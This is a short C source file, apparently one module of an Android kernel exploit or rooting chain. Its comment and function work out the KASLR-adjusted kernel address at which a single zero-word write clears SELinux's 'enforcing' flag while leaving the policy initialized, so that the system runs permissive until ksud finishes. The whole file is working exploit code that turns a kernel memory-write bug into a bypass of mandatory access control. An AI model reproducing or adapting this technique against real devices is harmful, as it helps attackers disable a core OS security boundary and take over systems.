/*
 * SELinux permissive window.
 *
 * One zero word ending exactly on `selinux_state.enforcing` (state - 7)
 * clears `enforcing` and the deprecated `checkreqprot`, and leaves
 * `initialized` = 1, so a later policy load still resolves domains.  This is
 * timer-native's proven write on these kernels, and the byte pattern is
 * verified against the BTF layout:
 *
 *   +0 enforcing, +1 checkreqprot, +2 initialized, +3.. policycap[]
 *
 * Enforcing is restored from userspace after ksud finishes.
 */
#include "wacom.h"

#define SELINUX_WINDOW_BACK 7

int selinux_window_target(unsigned long long slide, unsigned long long *out)
{
    unsigned long long state = SYM_SELINUX_STATE + slide;
    unsigned long long target = state - SELINUX_WINDOW_BACK;

    if (!is_writable(target, slide)) {
        wlog("[!] selinux: %#llx outside .data/.bss (link %#llx)\n",
             target, target - slide);
        return -1;
    }
    *out = target;
    return 0;
}
